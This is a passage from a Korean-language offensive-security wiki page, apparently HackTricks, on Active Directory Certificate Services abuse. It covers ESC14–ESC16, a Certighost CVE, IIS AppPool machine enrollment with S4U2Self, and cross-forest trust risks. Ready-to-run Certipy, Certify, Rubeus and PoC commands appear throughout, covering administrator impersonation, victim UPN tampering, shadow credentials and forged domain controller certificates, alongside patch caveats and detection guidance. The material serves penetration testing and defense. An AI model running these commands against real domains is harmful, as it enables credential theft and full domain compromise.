#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>시나리오 B: 대상에 X509RFC822(이메일)을 통한 취약한 매핑이 있음

- **과거 또는 조건부 전제 조건**: 대상의 `altSecurityIdentities`에 취약한 X509RFC822 매핑이 있고, 공격자가 등록자의 `mail` 특성을 편집할 수 있으며, 적절한 템플릿에 충돌하는 SID 바인딩 없이 해당 이메일이 클라이언트 인증서에 포함됩니다. 인증하려면 취약한 매핑을 여전히 허용하는 환경도 필요합니다. 전체 적용 모드에서는 취약한 매핑만 있는 인증서가 거부됩니다. 쓰기 가능한 `mail` 특성만으로는 조사 단서일 뿐입니다.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>시나리오 C: 대상에 X509IssuerSubject 매핑이 있음

- **전제 조건**: 대상의 `altSecurityIdentities`에 취약한 X509IssuerSubject 명시적 매핑이 있습니다. 공격자는 피해자 주체의 `cn` 또는 `dNSHostName` 특성을 설정해 대상의 X509IssuerSubject 매핑 주체와 일치시킬 수 있습니다. 그런 다음 공격자는 피해자로 인증서를 등록하고, 이 인증서를 사용해 대상으로 인증할 수 있습니다.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>시나리오 D: 대상에 X509SubjectOnly 매핑이 있음

- **전제 조건**: 대상의 `altSecurityIdentities`에 취약한 X509SubjectOnly 명시적 매핑이 있습니다. 공격자는 피해자 주체의 `cn` 또는 `dNSHostName` 특성을 대상의 X509SubjectOnly 매핑의 주체와 일치하도록 설정할 수 있습니다. 그런 다음 공격자는 피해자로 인증서를 등록하고, 이 인증서를 사용해 대상으로 인증할 수 있습니다.
### <span class="translation-source-anchor" id="concrete-operations"></span>구체적인 작업
#### <span class="translation-source-anchor" id="scenario-a"></span>시나리오 A

`Machine` 인증서 템플릿으로 인증서 요청

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 인증서 저장 및 변환

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 인증(인증서 사용)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

정리(선택 사항)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

다양한 공격 시나리오의 구체적인 공격 방법은 다음을 참조하세요: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu 애플리케이션 정책(CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>설명

[ESC15 최초 연구](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)에서는 V1 템플릿 요청에 포함된 애플리케이션 정책이 설정된 확장 키 사용을 덮어쓸 수 있는 방법을 설명합니다. **패치되지 않은 발급 CA**.<sup>[[15]](#references)</sup> 후보에는 필요한 주체/요청 속성을 허용하고 승인 또는 서명으로 인해 차단되지 않는, 게시되어 등록 가능한 템플릿도 필요합니다. 등록 권한만으로는 악용 가능성이 입증되지 않습니다. 인증서 요청 에이전트를 사용하려면 추가로 적합한 두 번째 템플릿과 등록 에이전트 제한 조건이 필요할 수 있습니다. 이 경로를 주장하기 전에 CA 패치 상태와 발급 결과를 확인하세요.

### <span class="translation-source-anchor" id="abuse-7"></span>악용

자세한 사용 예시는 [Certipy 권한 상승 문서](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu)를 참조하세요.<sup>[[14]](#references)</sup>


Certipy의 `find` 명령을 사용하면 CA가 패치되지 않은 경우 ESC15에 취약할 가능성이 있는 V1 템플릿을 식별하는 데 도움이 됩니다.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>시나리오 A: Schannel을 통한 직접 사칭

**1단계: "클라이언트 인증" 애플리케이션 정책과 대상 UPN을 주입해 인증서를 요청합니다.** 공격자 `attacker@corp.local`는 등록자가 주체를 지정할 수 있는 "WebServer" V1 템플릿을 사용해 `administrator@corp.local`을 대상으로 합니다.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: "등록자가 주체를 지정"하도록 허용하는 취약한 V1 템플릿입니다.
- `-application-policies 'Client Authentication'`: CSR의 애플리케이션 정책 확장에 OID `1.3.6.1.5.5.7.3.2`를 주입합니다.
- `-upn 'administrator@corp.local'`: 사칭을 위해 SAN에 UPN을 설정합니다.

**2단계: 발급받은 인증서를 사용해 Schannel(LDAPS)로 인증합니다.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>시나리오 B: 등록 에이전트 악용을 통한 PKINIT/Kerberos 사칭

**1단계: V1 템플릿("등록자가 주체를 제공함")에서 인증서를 요청하고, "인증서 요청 에이전트" 애플리케이션 정책을 주입합니다.** 이 인증서는 공격자(`attacker@corp.local`)가 등록 에이전트가 되는 데 사용됩니다. 목표가 에이전트 권한을 확보하는 것이므로 여기서는 공격자 자신의 ID에 UPN을 지정하지 않습니다.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: OID `1.3.6.1.4.1.311.20.2.1`을 주입합니다.

**2단계: "에이전트" 인증서를 사용하여 대상 권한 사용자 대신 인증서를 요청합니다.** 이 단계는 1단계의 인증서를 에이전트 인증서로 사용하는 ESC3 유사 단계입니다.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**3단계: "대리 요청" 인증서를 사용하여 권한 사용자로 인증합니다.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>CA에서 보안 확장 사용 안 함(전체 적용)-ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>설명

**ESC16(szOID_NTDS_CA_SECURITY_EXT 확장 누락을 통한 권한 상승)** 은 CA 전체에서 **szOID_NTDS_CA_SECURITY_EXT** SID 확장을 억제하는 것을 의미합니다. 이는 구성 상태를 나타낼 뿐, 인증서로 다른 계정에 인증할 수 있다는 증거는 아닙니다. 사칭하려면 관련 계정 특성 또는 매핑에 대한 제어 권한, 등록 가능한 클라이언트 인증 템플릿, 그리고 실제 도메인 컨트롤러나 서비스가 허용하는 인증서 매핑 경로도 필요합니다. Full Enforcement 모드의 패치된 KDC는 다른 강력한 매핑이 없는 한 SID 확장이 없는 인증서를 거부합니다. 아래 UPN 전용 Kerberos 절차는 약한 매핑을 여전히 허용하는 구형 또는 호환성 모드 KDC에만 적용됩니다. [Microsoft의 인증서 매핑 및 시행 지침](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)을 참조하세요.

세부 원리를 알아보려면 이 문서를 참조해도 됩니다.https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>악용

다음의 과거 UPN 전용 Kerberos 예제는 [Certipy의 ESC16 문서](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally)를 기반으로 합니다. 이 예제는 결과로 생성된 약한 매핑을 여전히 허용하는 KDC가 필요합니다. `StrongCertificateBindingEnforcement=1`은 2025년 9월 9일 Windows 보안 업데이트 이후 더 이상 지원되는 우회 설정이 아닙니다.<sup>[[14]](#references)</sup>

Active Directory 인증서 서비스(AD CS) 환경이 **ESC16**에 취약한지 확인하려면

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**1단계: 피해자 계정의 기존 UPN을 읽습니다(선택 사항 - 복원용).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**2단계: 피해자 계정의 UPN을 대상 관리자 `sAMAccountName`으로 변경합니다.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**3단계: (필요한 경우) "피해자" 계정의 자격 증명을 확보합니다(예: Shadow Credentials 이용).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**4단계: ESC16이 구성된 CA에서 계정이 등록할 수 있는 클라이언트 인증 템플릿(예: "User")을 사용해 "피해자" 사용자로 인증서를 요청합니다.** CA는 발급된 인증서에서 SID 보안 확장을 생략하지만, 이것만으로는 사용할 수 있는 인증 매핑이 설정되지 않습니다. Kerberos 자격 증명 캐시 환경 변수를 설정합니다(셸 명령):

```bash
export KRB5CCNAME=victim.ccache
```

그런 다음 인증서를 요청합니다:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**5단계: "피해자" 계정의 UPN을 되돌립니다.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**6단계: 이 취약한 매핑을 허용하는 구형 또는 호환성 모드 KDC에서 대상 관리자 계정으로 인증합니다.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>불량 LDAP/LSA 추적 콜백 ID 대체(Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>설명

**Certighost**는 CA가 발급 인증서에 포함할 ID를 확인하기 위해 요청자가 제공한 요청 속성을 신뢰하는 **AD CS 등록 추적/콜백 경로**를 악용합니다. 공개 PoC에서 조작된 요청에는 다음이 포함됩니다:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: CA가 연결할 공격자 제어 호스트/IP
- **`rmd`**: 가장할 **대상 도메인 컨트롤러의 DNS 이름**

CA가 해당 추적을 따르면 **SMB/LSA(`445`)** 및 **LDAP(`389`)** 를 통해 공격자에게 연결합니다. 공격자는 **실제 컴퓨터 계정** (보통 기본값인 **`ms-DS-MachineAccountQuota`** 를 통해 생성)을 사용합니다. 따라서 콜백 세션은 유효한 도메인 주체로 인증되지만, 불량 서비스는 다음과 같이 **대상 DC**의 ID 속성을 반환합니다:

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

CA가 **반환된 ID를 인증된 콜백 주체에 암호학적으로 결부하지 않으면**, 세션이 공격자 제어 컴퓨터 계정으로 인증되었더라도 **도메인 컨트롤러**용 인증서를 발급할 수 있습니다. 따라서 이 버그는 개념적으로 **Certifried**와 다릅니다. `dNSHostName` 같은 AD 속성을 다시 쓰는 대신, 공격자는 **CA 콜백에서 ID를 확인하는 과정 중 ID 데이터를 대체합니다**.<sup>[[2]](#references)</sup>

**유용한 사전 조건:**

- 권한이 낮은 **도메인 자격 증명**
- **컴퓨터 계정을 만들거나 재사용할 수 있는 권한**
- **CA**에서 공격자 제어 **포트 `389` 및 `445`** 로의 네트워크 연결 가능성
- 취약하거나 패치되지 않은 CA 요청 경로(Microsoft의 **2026년 7월 14일** 업데이트에는 **`cdc`에 대한 DC 유효성 검사**와 **확인된 SID 비교**가 추가됨)

그런 다음 생성된 **`.pfx`** 를 **PKINIT**에 사용하여 **`.ccache`** 를 만들 수 있으며, 공개된 PoC 흐름에서는 **대상 DC의 NT 해시**도 얻습니다. 이는 보통 **도메인을 완전히 장악**하기에 충분합니다.

### <span class="translation-source-anchor" id="abuse-9"></span>악용

공개 PoC는 전체 공격 과정을 자동화합니다:<sup>[[1]](#references)</sup>

1. 공격자가 제어하는 **컴퓨터 계정**을 만들거나 재사용합니다.
2. `389` 및 `445` 포트에서 **불량 LDAP 및 SMB/LSA 리스너**를 시작합니다.
3. 공격자가 제어하는 **`cdc`** 및 대상 **`rmd`** 특성이 포함된 인증서 요청을 제출합니다.
4. CA가 제어된 컴퓨터 계정으로 악성 리스너에 인증하도록 하되, ID 조회에는 **대상 DC** 특성을 응답으로 제공합니다.
5. CA가 서명한 **DC 인증서**를 받은 다음 **PKINIT**에 사용합니다.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

PoC에서 유용한 런타임 플래그:

- `--listener <ip>`: `cdc`에 알릴 콜백 IP를 명시적으로 선택합니다
- `--computer-name <NAME$>`: 새 계정을 만들지 않고 기존 컴퓨터 계정을 재사용합니다

**운영 참고 사항:**

- PoC는 **루트** 권한이 필요합니다. **권한 있는 포트** `389` 및 `445`에 바인딩하기 때문입니다.
- 익스플로잇에 성공하면 로컬에 **DC `.pfx`** 및 **Kerberos `.ccache`** 파일이 기록됩니다.
- 인증서가 **도메인 컨트롤러 계정**에 매핑되므로, 후속 작업으로 **인증서 기반 Kerberos 인증**, **DCSync**, 복구한 **컴퓨터 NT 해시** 재사용 등이 가능합니다.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>IIS AppPool 컴퓨터 계정 등록을 통한 동일 호스트 Administrator 권한 획득

`ApplicationPoolIdentity`로 실행되는 IIS 풀은 네트워크 리소스에 접근할 때 호스트의 **컴퓨터 계정**을 사용합니다. 따라서 `IIS AppPool\<POOL>`로 코드를 실행하면 로컬 토큰의 낮은 권한은 그대로 유지되지만, CA가 `HOST$`로 인증하는 AD CS 요청을 제출할 수 있습니다. 이는 아웃바운드 ID 전환이며, 토큰 가장이나 Potato 방식의 로컬 권한 상승은 아닙니다.<sup>[[19]](#references)[[20]](#references)</sup>

이 체인에는 도메인에 가입된 IIS 호스트, RPC를 통해 연결할 수 있는 엔터프라이즈 CA, 컴퓨터에 등록 권한이 있는 머신 인증 템플릿, PKINIT 지원, 그리고 KDC/SMB 연결성이 필요합니다. 사용자 지정 풀 ID는 아웃바운드 보안 주체를 바꾸므로, `HOST$`라고 가정하기 전에 풀이 실제로 `ApplicationPoolIdentity`를 사용하는지 확인합니다.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>공격자가 제어하는 키를 이용한 등록

IIS 서버 외부에서 키 쌍과 CSR을 생성하고 개인 키를 보관합니다. 침해된 작업자에서 **CSR만** 제출합니다. [Certi-Bhai ASPX PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)는 `CertificateAuthority.Request`를 인스턴스화하고, `CertificateTemplate:Machine`을 설정하고 `ICertRequest::Submit`을 호출한 뒤 발급된 인증서를 반환합니다. CA 구성 문자열 `CAHOST\CA-NAME`을 사용합니다. 일반적인 `Machine` 템플릿은 AD에서 주체를 구성하므로 요청자가 주체/SAN 데이터를 제공할 필요가 없습니다.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

반환된 인증서를 **보관 중인 대응 개인 키**와 결합합니다. `certutil -MergePFX machine_cert.cer machine_cert.pfx`는 Windows가 인증서를 접근 가능한 개인 키와 이미 연결할 수 있는 경우에만 작동합니다. PEM 파일이 별도인 경우에는 PKCS#12를 명시적으로 생성합니다:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

PFX를 PKINIT에 사용하고, 반환된 컴퓨터 TGT는 즉시 주입하지 말고 base64 형식으로 보관합니다:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self와 동일 호스트 서비스 대체

S4U2Self를 사용하면 서비스가 다른 사용자의 권한 데이터를 포함한 티켓을 **자기 자신에게** 발급받을 수 있습니다. 컴퓨터 TGT를 사용하면 Rubeus가 권한이 높은 사용자를 위한 티켓을 요청하고, 반환된 KRB-CRED의 서비스 이름을 CIFS로 바꾼 뒤 주입할 수 있습니다. 이는 로컬에서 사용하는 “자기 자신에게 위임” 기본 기능으로, S4U2Proxy나 `msDS-AllowedToDelegateTo` 항목이 필요하지 않습니다.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

대체된 티켓은 **동일한 컴퓨터 계정/키**에서 실행되는 서비스만 사용할 수 있습니다(여기서는 `HOST`의 CIFS). 이 티켓은 다른 도메인 컴퓨터에서도 사용할 수 있는 재사용 가능한 Administrator 티켓이 아닙니다. 또한 여기서 입증된 결과는 Administrator 권한으로 SMB/파일 시스템에 액세스하는 것이며, 로컬 `NT AUTHORITY\SYSTEM` 프로세스를 얻으려면 별도의 원격 실행 단계가 필요합니다.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>탐지 및 보안 강화

- CA에서 인증 서비스 이벤트 **4886** (요청 수신)과 **4887** (발급)를 대조해 IIS 서버 계정의 예상치 못한 `Machine` 템플릿 요청을 확인합니다.<sup>[[19]](#references)[[24]](#references)</sup>
- DC에서 인증서 사전 인증을 사용하면 이벤트 **4768**에 인증서 필드가 포함됩니다. 웹 서버 계정의 비정상적인 PKINIT TGT 요청에 경고를 설정합니다. 이어서 권한이 높은 가장된 ID와 동일한 호스트가 관련된 **4769** 요청을 확인합니다. Rubeus의 `/altservice`는 KRB-CRED 서비스 이름을 클라이언트 측에서 바꾸므로, DC 측 4769의 서비스 이름이 `cifs`인지 여부를 필수 조건으로 삼지 마세요.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- `w3wp.exe`의 CA RPC 엔드포인트 접속, 예상치 못한 ASPX 파일 생성, Kerberos 인증을 사용한 관리 공유 액세스, 비밀 정보 덤프 활동을 추적합니다. 가능하면 앱 계층의 CA RPC/KDC/SMB 액세스를 제한하고, 운영에 필요하지 않은 컴퓨터 등록 권한이나 컴퓨터 인증 템플릿을 제거합니다.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>수동태로 설명하는 인증서 악용을 통한 포리스트 침해

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>침해된 CA를 통한 포리스트 트러스트 무력화

**포리스트 간 등록** 구성은 비교적 간단하게 이루어집니다. 리소스 포리스트의 **루트 CA 인증서**는 관리자가 **계정 포리스트에 게시**하고, 리소스 포리스트의 **엔터프라이즈 CA** 인증서는 각 계정 포리스트의 **`NTAuthCertificates` 및 AIA 컨테이너에 추가**합니다. 명확히 말해, 이 구성은 PKI를 관리하는 다른 모든 포리스트에 대해 리소스 포리스트의 **CA가 완전한 통제권을 갖도록 합니다** . 이 CA가 **공격자에게 침해당하면**, 공격자는 리소스 포리스트와 계정 포리스트의 모든 사용자에 대한 인증서를 **위조할 수 있으므로** 포리스트의 보안 경계를 무너뜨릴 수 있습니다.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>외부 주체에 부여된 등록 권한

여러 포리스트가 있는 환경에서는 **인증서 템플릿을 게시**하고 **인증된 사용자 또는 외부 주체** (엔터프라이즈 CA가 속한 포리스트 외부의 사용자/그룹)에게 **등록 및 편집 권한을 허용**하는 엔터프라이즈 CA에 주의해야 합니다.\
트러스트를 통해 인증되면 AD는 **인증된 사용자 SID**를 사용자의 토큰에 추가합니다. 따라서 도메인에 **인증된 사용자에게 등록 권한을 허용하는** 템플릿이 있는 엔터프라이즈 CA가 있다면, 다른 포리스트의 사용자가 해당 템플릿에 **등록할 가능성이 있습니다**. 마찬가지로 템플릿에서 **외부 주체에 등록 권한을 명시적으로 부여하면** **포리스트 간 액세스 제어 관계가 형성되어**, 한 포리스트의 주체가 다른 포리스트의 템플릿에 **등록할 수 있게 됩니다**.

두 시나리오 모두 한 포리스트에서 다른 포리스트로 **공격 표면이 확대**됩니다. 공격자는 인증서 템플릿 설정을 악용해 외부 도메인에서 추가 권한을 획득할 수 있습니다.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [aniqfakhrul/CVE-2026-54121 PoC 저장소](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Certighost 기술 분석](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – SpecterOps 블로그](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned: Active Directory 인증서 서비스 악용](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, BloodHound GUI, 새로운 인증 및 요청 방식 등](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Shadow Credentials: 키 신뢰 계정 매핑을 악용한 계정 탈취](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – 강화된 키 사용의 이야기](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – RPC를 통한 AD Certificate Services 릴레이](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: YubiHSM을 사용한 ADCS CA 셸 액세스](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – ADCS ESC13 악용 기법](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – ADCS ESC14 악용 기법](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Certipy Wiki – 권한 상승(ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: 또 다른 AD CS ESC가 아니다](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: 잘못된 구성과 악용](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – “Delegate 2 Thyself” 다시 살펴보기](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – IIS AD CS 등록 PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – AD CS RPC 엔드포인트를 통한 IIS AppPool 권한 상승](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – 애플리케이션 풀 ID](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft의 ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Microsoft 공개 사양 – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – pkcs12 명령](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – 감사 인증 서비스](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – 이벤트 4768: Kerberos 인증 티켓이 요청됨](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – 이벤트 4769: Kerberos 서비스 티켓이 요청됨](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – AD CS PowerShell 악용 도구 키트](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
